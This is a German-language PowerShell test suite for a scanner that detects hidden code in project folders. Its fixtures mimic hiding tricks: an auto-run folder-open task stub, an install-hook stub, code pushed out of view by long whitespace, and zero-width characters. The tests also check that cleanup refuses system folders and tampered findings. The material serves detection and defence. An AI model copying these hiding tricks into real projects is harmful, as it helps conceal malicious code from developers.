        $null = Write-TestProjekteDatei -Ordner $o -Name '.git\config' -Zeilen @(
            '[core]'
            "`trepositoryformatversion = 0"
            "`tfilemode = false"
            "`teditor = code --wait"
            '[remote "origin"]'
            "`turl = https://example.invalid/beispiel.git"
            '[filter "lfs"]'
            "`tclean = git-lfs clean -- %f"
            "`tsmudge = git-lfs smudge -- %f"
            "`tprocess = git-lfs filter-process"
        )
        $null = Write-TestProjekteDatei -Ordner $o -Name '.git\hooks\pre-commit.sample' -Zeilen @('#!/bin/sh', 'exit 0')
        $null = Write-TestProjekteBytes -Ordner $o -Name 'logo.png' -Bytes (Get-TestProjektePngBytes)
        $null = Write-TestProjekteBytes -Ordner $o -Name 'Notiz.lnk' -Bytes (Get-TestProjekteLnkBytes -Ziel ([System.IO.Path]::Combine([Environment]::GetFolderPath('Windows'), 'notepad.exe')))
        $null = Write-TestProjekteDatei -Ordner $o -Name 'Webseite.url' -Zeilen @('[InternetShortcut]', 'URL=https://example.invalid/')
        $vorher = Get-TestProjekteStand -Ordner $o
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 $scan.Funde.Count ('Fehlalarme: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
        $nachher = Get-TestProjekteStand -Ordner $o
        Assert-WaechterGleich $vorher.Count $nachher.Count 'keine Dateien angelegt oder geloescht'
        foreach ($k in $vorher.Keys) { Assert-WaechterGleich $vorher[$k] $nachher[$k] ('Datei unveraendert: ' + $k) }
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Robustheit: kaputtes XML/JSON, gesperrte, leere und binaere Dateien, UTF-16/ANSI, Klammern und Umlaute' -Skript {
    $u = New-TestProjekteUmgebung
    $sperre = $null
    try {
        $t = Get-TestProjekteTeile
        $ae = [string][char]0x00E4; $ue = [string][char]0x00FC
        $kaputt = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'kaputt.vcxproj' -Zeilen @('<Project><ItemDefinitionGroup><PreBuildEvent><Command>echo build', $t.Versteckt)
        $aufgaben = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.vscode\tasks.json' -Zeilen @('{ "tasks": [ { "runOptions": { "runOn": "folderOpen" }, "command": "', $t.VersteckJson)
        $paket = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'package.json' -Zeilen @('{ "scripts": { "postinstall": ')
        $gesperrt = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'gesperrt.bat' -Zeilen @('@echo off', $t.Versteckt)
        $leer = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'leer.ps1' -Bytes ([byte[]]@())
        $binaer = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'binaer.ps1' -Bytes ([byte[]]@(0x4D, 0x00, 0x01, 0x02, 0x00, 0x41))
        $utf16 = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'utf16.ps1' -Zeilen @("Write-Output 'Start'", $t.Versteckt) -Kodierung UTF16LE
        $ansi = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'ansi.bat' -Zeilen @('@echo off', ('echo Pr' + $ue + 'fung'), $t.Versteckt) -Kodierung ANSI
        $klammer = Write-TestProjekteDatei -Ordner $u.Projekt -Name ('Pr' + $ue + 'f [2]\l' + $ae + 'uft [3].cmd') -Zeilen @('@echo off', $t.Versteckt) -Kodierung UTF8BOM
        $sperre = [System.IO.File]::Open($gesperrt, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $sperre.Dispose(); $sperre = $null
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        foreach ($p in @($kaputt, $aufgaben, $paket, $gesperrt, $leer, $binaer)) {
            Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $p).Count ('kein Fund und kein Absturz: ' + [System.IO.Path]::GetFileName($p))
        }
        $liste = [System.Collections.Generic.List[object]]::new()
        foreach ($p in @($utf16, $ansi, $klammer)) {
            $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $p -Kategorie 'Skriptdatei'
            Assert-WaechterGleich 'Mittel' $f.Schwere ('gelesen: ' + [System.IO.Path]::GetFileName($p))
            $liste.Add($f)
        }
        foreach ($f in $liste) {
            $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
            Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung ' + [System.IO.Path]::GetFileName([string]$f.Ort) + ': ' + $r.Text)
        }
        $b16 = [System.IO.File]::ReadAllBytes($utf16)
        Assert-WaechterWahr ($b16[0] -eq 0xFF -and $b16[1] -eq 0xFE) 'UTF-16-BOM bleibt'
        Assert-TestProjekteText ("Write-Output 'Start'" + "`r`n") ([System.Text.Encoding]::Unicode.GetString($b16, 2, $b16.Length - 2)) 'UTF-16-Inhalt ohne die Zeile'
        $bA = [System.IO.File]::ReadAllBytes($ansi)
        Assert-WaechterWahr ($bA[0] -eq 0x40) 'ANSI ohne BOM'
        Assert-WaechterWahr ([Array]::IndexOf($bA, [byte]0xFC) -ge 0) 'Umlaut als ANSI-Byte erhalten'
        Assert-TestProjekteText ('@echo off' + "`r`n" + 'echo Pr' + $ue + 'fung' + "`r`n") ([System.Text.Encoding]::GetEncoding(1252).GetString($bA)) 'ANSI-Inhalt ohne die Zeile'
        $bK = [System.IO.File]::ReadAllBytes($klammer)
        Assert-WaechterWahr ($bK[0] -eq 0xEF -and $bK[1] -eq 0xBB -and $bK[2] -eq 0xBF) 'UTF-8-BOM bleibt'
        $scan2 = Invoke-TestProjekteScan -Umgebung $u
        $null = Get-TestProjekteFund -Funde $scan2.Funde -Pfad $gesperrt -Kategorie 'Skriptdatei'
    } finally {
        if ($null -ne $sperre) { $sperre.Dispose() }
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Fundgrenze je Datei: mehr als 5 Stellen ergeben 5 Einzelfunde und 1 Sammelfund' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $polster = [string]::new([char]' ', 200)
        $zeilen = [System.Collections.Generic.List[string]]::new()
        for ($i = 1; $i -le 7; $i++) { $zeilen.Add(('int wert' + $i + ' = ' + $i + ';' + $polster + 'Console.WriteLine("test");')) }
        $viele = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Viele.cs' -Zeilen $zeilen.ToArray()
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $funde = Get-TestProjekteFunde -Funde $scan.Funde -Pfad $viele
        Assert-WaechterGleich 6 $funde.Count ('Funde: ' + (Get-TestProjekteUebersicht -Funde $funde))
        $sammel = 0; $einzeln = 0
        foreach ($f in $funde) {
            if ($f.Name -eq 'Weitere Stellen') {
                $sammel++
                Assert-WaechterGleich 6 $f.Zeile 'Sammelfund ab Zeile 6'
                Assert-WaechterWahr ($null -eq $f.Aktion -or [string]$f.Aktion.Typ -eq 'Keine') 'Sammelfund ohne Aktion (Typ Keine)'
            } else { $einzeln++ }
        }
        Assert-WaechterGleich 1 $sammel 'ein Sammelfund'
        Assert-WaechterGleich 5 $einzeln 'fuenf Einzelfunde'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Doppelmeldung: schon gemeldete Datei (Register-WaechterGemeldet) wird nicht noch einmal gemeldet' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $a = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', $t.Versteckt)
        $b = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'zweite.bat' -Zeilen @('@echo off', $t.Versteckt)
        $k = New-TestProjekteKontext -Umgebung $u
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $a -Schwere 'Kritisch') 'erste Registrierung (anderes Modul, Kritisch)'
        $scan = Invoke-TestProjekteScan -Umgebung $u -Kontext $k
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $a).Count 'schon gemeldet'
        $fb = Get-TestProjekteFund -Funde $scan.Funde -Pfad $b -Kategorie 'Skriptdatei'
        Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k -Art Datei -Schluessel $b -Schwere ([string]$fb.Schwere)) 'eigener Fund wird mit seiner Schwere registriert'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Doppelmeldung nach Schwere: frueherer Info-Fund unterdrueckt spaeteren Hoch-Fund nicht, frueherer Hoch-Fund unterdrueckt ihn' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $tool = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'tool.py' -Zeilen @('import os', ('x = 1' + [string]::new([char]' ', 200) + 'print("test")'), 'print(x)')
        $npmrc = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.npmrc' -Zeilen @('registry=https://example.invalid/npm/')
        $k1 = New-TestProjekteKontext -Umgebung $u
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k1 -Art Datei -Schluessel $tool -Schwere 'Info') 'Info zuerst registriert (anderes Modul)'
        $s1 = Invoke-TestProjekteScan -Umgebung $u -Kontext $k1
        Test-TestProjekteAlleGueltig -Funde $s1.Funde
        $f = Get-TestProjekteFund -Funde $s1.Funde -Pfad $tool -Kategorie 'Versteckter Code'
        Assert-WaechterGleichExakt 'Hoch' ([string]$f.Schwere) 'Hoch-Fund trotz frueherem Info-Fund'
        Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k1 -Art Datei -Schluessel $tool -Schwere 'Hoch') 'Registrierung auf Hoch angehoben'
        Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k1 -Art Datei -Schluessel $tool -Schwere 'Kritisch') 'ein spaeterer Kritisch-Fund bliebe sichtbar'
        $k2 = New-TestProjekteKontext -Umgebung $u
        Assert-WaechterWahr (Register-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $tool -Schwere 'Hoch') 'Hoch zuerst registriert (anderes Modul)'
        $s2 = Invoke-TestProjekteScan -Umgebung $u -Kontext $k2
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $s2.Funde -Pfad $tool).Count ('frueherer Hoch-Fund unterdrueckt den Hoch-Fund: ' + (Get-TestProjekteUebersicht -Funde $s2.Funde))
        $i = Get-TestProjekteFund -Funde $s2.Funde -Pfad $npmrc -Kategorie 'Paket-Skript'
        Assert-WaechterGleichExakt 'Info' ([string]$i.Schwere) 'fremde Registry: Info'
        Assert-WaechterWahr (Test-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $npmrc -Schwere 'Info') 'eigener Info-Fund registriert'
        Assert-WaechterFalsch (Test-WaechterGemeldet -Kontext $k2 -Art Datei -Schluessel $npmrc -Schwere 'Hoch') 'eigener Info-Fund verdeckt keinen spaeteren Hoch-Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Schnell-Modus, KomplettScan und Projektordner: ohne Programmdateien, fehlender Ordner, Standardordner, verschachtelte Angaben' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $p = Write-TestProjekteMsBuild -Ordner $u.Projekt
        $pe = Get-TestProjektePeBytes
        $bild = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'bild.png' -Bytes $pe
        $werkzeug = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'werkzeug.exe' -Bytes $pe
        $voll = Invoke-TestProjekteScan -Umgebung $u
        $null = Get-TestProjekteFund -Funde $voll.Funde -Pfad $bild -Kategorie 'Binaerdatei'
        $null = Get-TestProjekteFund -Funde $voll.Funde -Pfad $werkzeug -Kategorie 'Binaerdatei'
        $schnell = Invoke-TestProjekteScan -Umgebung $u -Schnell
        Test-TestProjekteAlleGueltig -Funde $schnell.Funde
        $null = Get-TestProjekteFund -Funde $schnell.Funde -Pfad $p.Beispiel -Kategorie 'Build-Ereignis'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $schnell.Funde -Pfad $bild).Count '-Schnell: getarnte Datei ohne Bezug nicht geprueft'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $schnell.Funde -Pfad $werkzeug).Count '-Schnell: Programmdateien nicht geprueft'
        $kk = New-WaechterKontext -Modus KomplettScan -ProjektPfade @($u.Projekt) -DatenOrdner $u.Daten -KeineFragen
        $komplett = Invoke-TestProjekteScan -Umgebung $u -Kontext $kk
        Test-TestProjekteAlleGueltig -Funde $komplett.Funde
        $null = Get-TestProjekteFund -Funde $komplett.Funde -Pfad $p.Beispiel -Kategorie 'Build-Ereignis'
        $null = Get-TestProjekteFund -Funde $komplett.Funde -Pfad $p.Werkzeug -Kategorie 'MSBuild-Aufgabe'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $komplett.Funde -Pfad $bild).Count 'KomplettScan: getarnte Datei bleibt fuer Bibliotheken'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $komplett.Funde -Pfad $werkzeug).Count 'KomplettScan: Programmdatei bleibt fuer Bibliotheken'
        $fehlt =Invoke-TestProjekteScan -Umgebung $u -Pfad ([System.IO.Path]::Combine($u.Wurzel, 'gibt-es-nicht'))
        Assert-WaechterGleich 0 $fehlt.Funde.Count 'fehlender Ordner: keine Funde, kein Fehler'
        $standard = [System.Collections.Generic.List[string]]::new()
        foreach ($s in (Get-WaechterStandardProjektPfade)) { $standard.Add($s) }
        $wurzeln = Get-ProjektWurzeln -Kontext ([pscustomobject]@{ ProjektPfade = [string[]]@() })
        foreach ($w in $wurzeln) { Assert-WaechterEnthaelt $standard $w 'ohne -ProjektPfade nur Standardordner' }
        if ($standard.Count -gt 0) { Assert-WaechterWahr ($wurzeln.Count -gt 0) 'ohne -ProjektPfade werden die Standardordner gescannt' }
        $innen = [System.IO.Path]::Combine($u.Projekt, 'unter')
        [void][System.IO.Directory]::CreateDirectory($innen)
        $w2 = Get-ProjektWurzeln -Kontext ([pscustomobject]@{ ProjektPfade = [string[]]@($u.Projekt, $innen, ($u.Projekt + '\')) })
        Assert-WaechterGleich 1 $w2.Count 'innerer und doppelter Ordner werden zusammengefasst'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

function Assert-TestProjekteGleicheFunde {
    param([Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Erwartet, [Parameter(Mandatory = $true)][AllowEmptyCollection()][object]$Ist, [string]$Nachricht = 'Funde')
    $a = @($Erwartet); $b = @($Ist)
    Assert-WaechterGleich $a.Count $b.Count ($Nachricht + ': Anzahl (' + (Get-TestProjekteUebersicht -Funde $a) + ' / ' + (Get-TestProjekteUebersicht -Funde $b) + ')')
    for ($i = 0; $i -lt $a.Count; $i++) {
        foreach ($feld in @('Ort', 'Kategorie', 'Schwere', 'Titel', 'Zeile', 'Name', 'Wert', 'Beschreibung')) {
            Assert-TestProjekteText ([string]$a[$i].$feld) ([string]$b[$i].$feld) ($Nachricht + ': Fund ' + $i + ' ' + $feld)
        }
        Assert-TestProjekteText (@($a[$i].Indikatoren) -join ',') (@($b[$i].Indikatoren) -join ',') ($Nachricht + ': Fund ' + $i + ' Indikatoren')
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Leistung: Vorlesen (parallel, nur lesend) aendert weder Funde noch Reihenfolge noch Dateien; gesperrte Datei und kaputter Vorleser wie ohne Vorlesen' -Skript {
    $u = New-TestProjekteUmgebung
    $alt = @{ Ab = $script:ProjektVorlesenAb; Threads = $script:ProjektVorlesenThreads; Fenster = $script:ProjektVorlesenFenster; Text = $script:ProjektVorleserText }
    $sperre = $null
    try {
        $p = Write-TestProjekteMsBuild -Ordner $u.Projekt
        $pe = Get-TestProjektePeBytes
        $bild = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'bild.png' -Bytes $pe
        $werkzeug = Write-TestProjekteBytes -Ordner $u.Projekt -Name 'werkzeug.exe' -Bytes $pe
        $tool = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'tool.py' -Zeilen @('import os', ('x = 1' + [string]::new([char]' ', 200) + 'print("test")'), 'print(x)')
        $null = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.npmrc' -Zeilen @('registry=https://example.invalid/npm/')
        $png = Get-TestProjektePngBytes
        for ($n = 0; $n -lt 40; $n++) {
            $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'src')) -Name ('k' + $n + '.cs') -Zeilen @(('class K' + $n + ' { }'))
            $null = Write-TestProjekteDatei -Ordner ([System.IO.Path]::Combine($u.Projekt, 'js')) -Name ('m' + $n + '.js') -Zeilen @(('console.log("test ' + $n + '");'))
            $null = Write-TestProjekteBytes -Ordner ([System.IO.Path]::Combine($u.Projekt, 'bilder')) -Name ('b' + $n + '.png') -Bytes $png
        }
        $gesperrt = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'gesperrt.js' -Zeilen @('console.log("test");')
        $vorher = Get-TestProjekteStand -Ordner $u.Projekt
        $sperre = [System.IO.File]::Open($gesperrt, [System.IO.FileMode]::Open, [System.IO.FileAccess]::Read, [System.IO.FileShare]::None)
        $script:ProjektVorlesenAb = [int]::MaxValue
        $ohne = Invoke-TestProjekteScan -Umgebung $u
        $mOhne = $script:ProjektLetzteMessung
        Test-TestProjekteAlleGueltig -Funde $ohne.Funde
        Assert-WaechterGleich 0 $mOhne.Vorleser 'ohne Vorlesen: keine Leser'
        $null = Get-TestProjekteFund -Funde $ohne.Funde -Pfad $p.Beispiel -Kategorie 'Build-Ereignis'
        $null = Get-TestProjekteFund -Funde $ohne.Funde -Pfad $bild -Kategorie 'Binaerdatei'
        $null = Get-TestProjekteFund -Funde $ohne.Funde -Pfad $werkzeug -Kategorie 'Binaerdatei'
        $null = Get-TestProjekteFund -Funde $ohne.Funde -Pfad $tool -Kategorie 'Versteckter Code'
        Assert-WaechterWahr ($mOhne.Fehler -ge 1) ('gesperrte Datei als Fehler gezaehlt: ' + $mOhne.Fehler)
        $script:ProjektVorlesenAb = 1; $script:ProjektVorlesenThreads = 3; $script:ProjektVorlesenFenster = 5
        $mit = Invoke-TestProjekteScan -Umgebung $u
        $mMit = $script:ProjektLetzteMessung
        Assert-WaechterGleich 3 $mMit.Vorleser 'mit Vorlesen: 3 Leser'
        Assert-WaechterWahr ($mMit.VorlesenDateien -ge 120 -and $mMit.VorlesenDateien -le $mMit.Dateien) ('vorzulesende Dateien: ' + $mMit.VorlesenDateien + ' von ' + $mMit.Dateien)
        Assert-WaechterGleich 0 $mMit.VorlesenOffen 'alle Leser beendet'
        Assert-TestProjekteGleicheFunde -Erwartet $ohne.Funde -Ist $mit.Funde -Nachricht 'mit Vorlesen'
        Assert-WaechterGleich $mOhne.Fehler $mMit.Fehler 'gleich viele Fehler (gesperrte Datei)'
        Assert-WaechterGleich $mOhne.Geprueft $mMit.Geprueft 'gleich viele Dateien geprueft'
        Assert-WaechterGleich $mOhne.MBGelesen $mMit.MBGelesen 'Pruefung liest gleich viel'
        $script:ProjektVorleserText = 'param($Schlange, $Haupt) throw ''Vorleser-Test'''
        $kaputt = Invoke-TestProjekteScan -Umgebung $u
        Assert-TestProjekteGleicheFunde -Erwartet $ohne.Funde -Ist $kaputt.Funde -Nachricht 'kaputter Vorleser'
        Assert-WaechterGleich 0 $script:ProjektLetzteMessung.VorlesenOffen 'kaputte Leser beendet'
        $sperre.Dispose(); $sperre = $null
        $nachher = Get-TestProjekteStand -Ordner $u.Projekt
        Assert-WaechterGleich $vorher.Count $nachher.Count 'gleich viele Dateien'
        foreach ($k in $vorher.Keys) { Assert-TestProjekteText ([string]$vorher[$k]) ([string]$nachher[$k]) ('unveraendert: ' + [System.IO.Path]::GetFileName([string]$k)) }
    } finally {
        if ($null -ne $sperre) { $sperre.Dispose() }
        $script:ProjektVorlesenAb = $alt.Ab; $script:ProjektVorlesenThreads = $alt.Threads; $script:ProjektVorlesenFenster = $alt.Fenster; $script:ProjektVorleserText = $alt.Text
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung Sicherheit: Systemordner, Geraete-/Netzpfade, falscher Hash/Ausschnitt/Typ, ohne Bestaetigung, seit dem Scan geaendert' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $t = Get-TestProjekteTeile
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', 'echo Starte ...', $t.Versteckt)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $json = ConvertTo-Json -InputObject (Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Skriptdatei') -Depth 12
        $k = $scan.Kontext
        $vorher = Get-WaechterDateiHash -Pfad $start
        $faelle = [System.Collections.Generic.List[object]]::new()
        $faelle.Add(@{ Name = 'Windows-Ordner'; Erwartet = 'fehler'; Pfad = [System.IO.Path]::Combine([Environment]::GetFolderPath('Windows'), 'System32\drivers\etc\hosts') })
        $faelle.Add(@{ Name = 'Programme-Ordner'; Erwartet = 'fehler'; Pfad = [System.IO.Path]::Combine([Environment]::GetFolderPath('ProgramFiles'), 'Beispiel\start.bat') })
        $faelle.Add(@{ Name = 'Geraetepfad \\?\'; Erwartet = 'fehler'; Pfad = ('\\?\' + $start) })
        $faelle.Add(@{ Name = 'Geraetepfad \\.\'; Erwartet = 'fehler'; Pfad = ('\\.\' + $start) })
        $faelle.Add(@{ Name = 'Netzwerkpfad'; Erwartet = 'fehler'; Pfad = '\\server.example.invalid\freigabe\start.bat' })
        $faelle.Add(@{ Name = 'relativer Pfad'; Erwartet = 'fehler'; Pfad = 'start.bat' })
        $faelle.Add(@{ Name = '8.3-Kurzname'; Erwartet = 'fehler'; Pfad = 'C:\PROGRA~1\Beispiel\start.bat' })
        $faelle.Add(@{ Name = 'Datenstrom'; Erwartet = 'fehler'; Pfad = ($start + ':versteckt') })
        $faelle.Add(@{ Name = 'falscher Hash'; Erwartet = 'fehler'; Hash = 'abc' })
        $faelle.Add(@{ Name = 'anderer Ausschnitt'; Erwartet = 'uebersprungen'; Ausschnitt = 'echo anders' })
        $faelle.Add(@{ Name = 'Ausschnitt mit unsichtbarem Zeichen'; Erwartet = 'uebersprungen'; Ausschnitt = ([string](ConvertFrom-Json -InputObject $json).Aktion.Details.Ausschnitt + [string][char]0x200B) })
        $faelle.Add(@{ Name = 'Zeile nicht in Zeilen'; Erwartet = 'uebersprungen'; Zeile = 1 })
        $faelle.Add(@{ Name = 'unbekannter Modus'; Erwartet = 'fehler'; Modus = 'AllesLoeschen' })
        $faelle.Add(@{ Name = 'Typ Datei'; Erwartet = 'uebersprungen'; Typ = 'Datei' })
        foreach ($fall in $faelle) {
            $kopie = ConvertFrom-Json -InputObject $json
            if ($fall.ContainsKey('Pfad')) { $kopie.Aktion.Pfad = $fall.Pfad }
            if ($fall.ContainsKey('Hash')) { $kopie.Aktion.Details.DateiHash = $fall.Hash }
            if ($fall.ContainsKey('Ausschnitt')) { $kopie.Aktion.Details.Ausschnitt = $fall.Ausschnitt }
            if ($fall.ContainsKey('Zeile')) { $kopie.Aktion.Details.Zeile = $fall.Zeile }
            if ($fall.ContainsKey('Modus')) { $kopie.Aktion.Details.Modus = $fall.Modus }
            if ($fall.ContainsKey('Typ')) { $kopie.Aktion.Typ = $fall.Typ }
            $r = Invoke-WaechterProjektBereinigung -Fund $kopie -Kontext $k -Bestaetigt
            Assert-WaechterGleich $fall.Erwartet $r.Ergebnis ($fall.Name + ': ' + $r.Text)
            Assert-WaechterWahr (-not [string]::IsNullOrWhiteSpace([string]$r.Text)) ($fall.Name + ': Grund angegeben')
            $v = Get-WaechterProjektBereinigungVorschau -Fund $kopie -Kontext $k
            Assert-WaechterFalsch $v.Machbar ($fall.Name + ': Vorschau nicht machbar')
        }
        $leer = Invoke-WaechterProjektBereinigung -Fund $null -Kontext $k -Bestaetigt
        Assert-WaechterGleich 'fehler' $leer.Ergebnis 'kein Fund'
        $ohne = Invoke-WaechterProjektBereinigung -Fund (ConvertFrom-Json -InputObject $json) -Kontext ([pscustomobject]@{ Fragen = $false; Bestaetigt = $false })
        Assert-WaechterGleich 'uebersprungen' $ohne.Ergebnis 'ohne Bestaetigung und ohne Rueckfrage'
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $start) 'nichts geaendert'
        Assert-WaechterFalsch ([System.IO.Directory]::Exists(([System.IO.Path]::Combine($u.Daten, 'Quarantaene\Sicherungen')))) 'keine Sicherung angelegt'
        [System.IO.File]::AppendAllText($start, ('echo neu' + "`r`n"))
        $geaendert = Invoke-WaechterProjektBereinigung -Fund (ConvertFrom-Json -InputObject $json) -Kontext $k -Bestaetigt
        Assert-WaechterGleich 'uebersprungen' $geaendert.Ergebnis 'seit dem Scan geaendert'
        Assert-WaechterWahr ([string]$geaendert.Text).Contains('neu scannen') ('Hinweis: ' + $geaendert.Text)
        Assert-WaechterWahr ([System.IO.File]::ReadAllText($start)).EndsWith(('echo neu' + "`r`n")) 'Datei nicht angefasst'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Systemordner der Bereinigung nur aus GetFolderPath und Registry: umgebogenes SystemRoot/windir/ProgramFiles (nur im Prozess) aendert die Sperren nicht' -Skript {
    $u = New-TestProjekteUmgebung
    $namen = @('SystemRoot', 'windir', 'ProgramFiles', 'ProgramFiles(x86)', 'ProgramW6432')
    $alt = @{}
    foreach ($n in $namen) { $alt[$n] = [Environment]::GetEnvironmentVariable($n, [System.EnvironmentVariableTarget]::Process) }
    try {
        $t = Get-TestProjekteTeile
        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', 'echo Starte ...', $t.Versteckt)
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $fund = ConvertTo-TestProjekteBericht -Fund (Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Skriptdatei')
        $vorher = (Get-ProjektSystemOrdner).ToArray()
        foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, $u.Wurzel, [System.EnvironmentVariableTarget]::Process) }
        $k = New-TestProjekteKontext -Umgebung $u
        $nachher = (Get-ProjektSystemOrdner).ToArray()
        Assert-WaechterGleich $vorher.Count $nachher.Count ('gleich viele Systemordner: ' + ($nachher -join ' | '))
        for ($i = 0; $i -lt $vorher.Count; $i++) { Assert-TestProjekteText $vorher[$i] $nachher[$i] ('Systemordner ' + $i) }
        $windows = ([Environment]::GetFolderPath([Environment+SpecialFolder]::Windows)).TrimEnd([char]'\')
        $gesperrt = $false
        foreach ($s in $nachher) {
            Assert-WaechterFalsch (($u.Projekt + '\').StartsWith($s + '\', [System.StringComparison]::OrdinalIgnoreCase)) ('Projektordner liegt nicht unter dem Systemordner ' + $s)
            if ([string]::Equals($s, $windows, [System.StringComparison]::OrdinalIgnoreCase)) { $gesperrt = $true }
        }
        Assert-WaechterWahr $gesperrt 'echter Windows-Ordner in der Liste'
        $v = Get-WaechterProjektBereinigungVorschau -Fund $fund -Kontext $k
        Assert-WaechterWahr $v.Machbar ('Bereinigung im Projekt bleibt machbar: ' + $v.Fehler)
        $kopie = ConvertTo-TestProjekteBericht -Fund $fund
        $kopie.Aktion.Pfad = [System.IO.Path]::Combine($windows, 'System32\drivers\etc\hosts')
        $w = Get-WaechterProjektBereinigungVorschau -Fund $kopie -Kontext $k
        Assert-WaechterFalsch $w.Machbar 'Windows-Ordner nicht machbar'
        Assert-WaechterWahr ([string]$w.Fehler).Contains('nie bereinigt') ('Grund Systemordner: ' + $w.Fehler)
    } finally {
        foreach ($n in $namen) { [Environment]::SetEnvironmentVariable($n, $alt[$n], [System.EnvironmentVariableTarget]::Process) }
        Remove-WaechterTestOrdner -Pfad $u.Wurzel
    }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung: unsichtbare Zeichen nur aus der Liste, sichtbare Zeichen abgelehnt' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $pfad = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Namen.cs' -Zeilen @(('int ab' + [char]0x200B + 'c = 1;'), 'int abc = 2;')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        $json = ConvertTo-Json -InputObject (Get-TestProjekteFund -Funde $scan.Funde -Pfad $pfad -Kategorie 'Unsichtbare Zeichen') -Depth 12
        $vorher = Get-WaechterDateiHash -Pfad $pfad
        $kopie = ConvertFrom-Json -InputObject $json
        $kopie.Aktion.Details.Zeichen = @('U+0061')
        $r = Invoke-WaechterProjektBereinigung -Fund $kopie -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'fehler' $r.Ergebnis ('sichtbares Zeichen: ' + $r.Text)
        Assert-WaechterGleich $vorher (Get-WaechterDateiHash -Pfad $pfad) 'nichts geaendert'
        $r2 = Invoke-WaechterProjektBereinigung -Fund (ConvertFrom-Json -InputObject $json) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r2.Ergebnis ('Bereinigung: ' + $r2.Text)
        Assert-TestProjekteText ('int abc = 1;' + "`r`n" + 'int abc = 2;' + "`r`n") ([System.IO.File]::ReadAllText($pfad)) 'nur das unsichtbare Zeichen entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

